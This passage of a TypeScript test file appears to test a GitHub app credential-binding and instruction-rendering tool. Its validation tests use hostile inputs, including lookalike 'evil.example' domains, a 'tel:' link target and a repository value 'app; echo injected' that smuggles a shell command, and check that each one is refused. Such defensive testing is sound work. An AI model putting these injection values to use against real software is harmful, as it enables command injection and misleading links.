      "binding_unverified",
      "binding_failing",
      "credential_not_updated",
      "previous_value_still_valid",
      "invalid_private_key",
      "app_credentials_invalid",
      "installation_not_found",
      "installation_suspended",
      "missing_permission",
      "excessive_permission",
      "repository_not_accessible",
      "poc_protection_not_enforced",
      "oauth_token_rejected",
      "organization_mismatch",
      "team_not_accessible",
      "health_check_failed",
    ];
    for (const code of allCodes) {
      for (const target of linkTargets) {
        expect(() => describeDiagnosis({ code, target }), `${code} must refuse ${target}`).toThrow(RangeError);
      }
    }

    for (const code of ["missing_permission", "excessive_permission"] as const) {
      for (const badPermission of [
        "pull_requests:super",
        "pull_requests:READ",
        "pull_requests:",
        "pull_requests:write:admin",
        "evil.example:read",
      ]) {
        expect(
          () => describeDiagnosis({ code, target: badPermission }),
          `${code} must refuse ${badPermission}`,
        ).toThrow(RangeError);
      }
    }

    for (const code of allCodes) {
      if (code === "missing_permission" || code === "excessive_permission") continue;
      expect(
        () => describeDiagnosis({ code, target: "pull_requests:write" }),
        `${code} must refuse colon target`,
      ).toThrow(RangeError);
    }

    for (const code of ["repository_not_accessible", "poc_protection_not_enforced"] as const) {
      for (const badRepo of ["acme/www.evil.example", "acme/WWW.evil.example"]) {
        expect(() => describeDiagnosis({ code, target: badRepo }), `${code} must refuse ${badRepo}`).toThrow(
          RangeError,
        );
      }
    }

    const commandOnlyRecipe: RecipeText = {
      ...BASE_RECIPE_TEXT,
      actions: [{ variant: "command", text: "factory secrets set github.app_key --binding bind-gh-1" }],
    };
    const rejectedRender = renderInstructions(BASE_PREPARATION, BASE_BINDING, commandOnlyRecipe, {
      missing: [{ code: "previous_value_still_valid", target: "www.evil.example" }],
    });
    expect(rejectedRender).toStrictEqual({ ok: false, error: { rejected: "invalid_instructions" } });

    const unvalidatedWithSchemeTarget: Instructions = JSON.parse(
      JSON.stringify({
        ...commandOnlyRecipe,
        missing: [{ code: "previous_value_still_valid", target: "tel:18005550123" }],
        agentReason: "Missing access.",
      }),
    );
    expect(() => instructionsText(unvalidatedWithSchemeTarget)).toThrow(RangeError);

    const unvalidatedWithDomainPath: Instructions = JSON.parse(
      JSON.stringify({
        ...commandOnlyRecipe,
        missing: [{ code: "repository_not_accessible", target: "evil.example/reset" }],
        agentReason: "Missing access.",
      }),
    );
    expect(() => instructionsText(unvalidatedWithDomainPath)).toThrow(RangeError);
  });

  // Why: a step may finish only on a validated met StepObservationRef belonging to that exact step;
  // another step's proof, a non-met reference, or a blank reference must be refused.
  it("nextCheck and verify_ok carry StepObservationRef and refuse another step's or blank proof", () => {
    const observedAt = "2026-12-22T10:00:00.000Z";
    const metForStepA: ExternalObservation = {
      variant: "met",
      stepId: "hs-1",
      evidenceRef: "obs-met-1",
      observedAt,
    };
    const metForStepB: ExternalObservation = {
      variant: "met",
      stepId: "hs-2",
      evidenceRef: "obs-met-2",
      observedAt,
    };
    const schedule = { recheckAfterMs: [2_000, 5_000], reconcileIntervalMs: 300_000 };

    const decision = nextCheck({
      ...schedule,
      stepId: "hs-1",
      observation: metForStepA,
      checkIndex: 0,
      delayedNoticeSent: false,
    });
    const expectedRef: StepObservationRef = {
      kind: "observation",
      stepId: "hs-1",
      evidenceRef: "obs-met-1",
      result: "met",
      observedAt,
    };
    expect(decision).toStrictEqual({ action: "verify_ok", observationRef: expectedRef });

    expect(() =>
      nextCheck({
        ...schedule,
        stepId: "hs-1",
        observation: metForStepB,
        checkIndex: 0,
        delayedNoticeSent: false,
      }),
    ).toThrow(RangeError);

    const verifying = run(openStep(STEP), [{ type: "external_observed" }]);
    expect(() =>
      stepTransition(verifying, {
        type: "verify_ok",
        observationRef: { ...expectedRef, stepId: "hs-2" },
      }),
    ).toThrow(RangeError);
    expect(() =>
      stepTransition(verifying, {
        type: "verify_ok",
        observationRef: { ...expectedRef, evidenceRef: " " },
      }),
    ).toThrow(RangeError);
    expect(() =>
      stepTransition(verifying, {
        type: "verify_ok",
        observationRef: { ...expectedRef, result: "unmet" },
      }),
    ).toThrow(RangeError);
    const finished = stepTransition(verifying, {
      type: "verify_ok",
      observationRef: expectedRef,
    });
    expect(finished).toStrictEqual({
      ok: true,
      value: {
        state: { tag: "done", step: STEP, observationRef: expectedRef },
        effects: [{ kind: "send_outcome", stepId: "hs-1" }],
      },
    });
  });

  // Why: binding facts are required on renderInstructions so no caller can render instructions
  // without validated binding parameters matching the recipe.
  it("renderInstructions requires validated binding facts and refuses missing or hostile bindings", () => {
    const commandOnlyRecipe: RecipeText = {
      ...BASE_RECIPE_TEXT,
      actions: [{ variant: "command", text: "factory secrets set github.app_key --binding bind-gh-1" }],
    };
    const okRes = renderInstructions(BASE_PREPARATION, BASE_BINDING, commandOnlyRecipe);
    if (okRes.ok !== true) expect.unreachable();

    const missingBinding = renderInstructions(
      BASE_PREPARATION,
      undefined as unknown as BindingFacts,
      commandOnlyRecipe,
    );
    expect(missingBinding).toStrictEqual({ ok: false, error: { rejected: "invalid_parameter", field: "binding" } });

    const hostileBinding = renderInstructions(
      BASE_PREPARATION,
      { ...BASE_BINDING, repository: "app; echo injected" },
      commandOnlyRecipe,
    );
    expect(hostileBinding).toStrictEqual({ ok: false, error: { rejected: "invalid_parameter", field: "binding" } });
  });

  // Why: unknown observation variants must throw rather than return undefined, and sparse schedules
  // must be declined because JSON cannot carry holes.
  it("nextCheck throws on unknown observation variants and declines sparse arrays", () => {
    const schedule = { recheckAfterMs: [2_000, 5_000], reconcileIntervalMs: 300_000 };
    expect(() =>
      nextCheck({
        ...schedule,
        stepId: "hs-1",
        observation: { variant: "unexpected" } as unknown as ExternalObservation,
        checkIndex: 0,
        delayedNoticeSent: false,
      }),
    ).toThrow(RangeError);

    const sparseRecheck: number[] = [];
    sparseRecheck[1] = 5_000;
    sparseRecheck[2] = 30_000;
    expect(() =>
      nextCheck({
        stepId: "hs-1",
        observation: {
          variant: "not_found",
          stepId: "hs-1",
          evidenceRef: "obs-nf-1",
          observedAt: OBSERVED_AT,
        },
        recheckAfterMs: sparseRecheck,
        reconcileIntervalMs: 300_000,
        checkIndex: 0,
        delayedNoticeSent: false,
      }),
    ).toThrow(RangeError);

    const sparseRemind: number[] = [];
    sparseRemind[1] = HOUR;
    expect(() => openStep({ stepId: "hs-1", remindAfterMs: sparseRemind as unknown as [number, ...number[]] })).toThrow(
      RangeError,
    );
  });
});
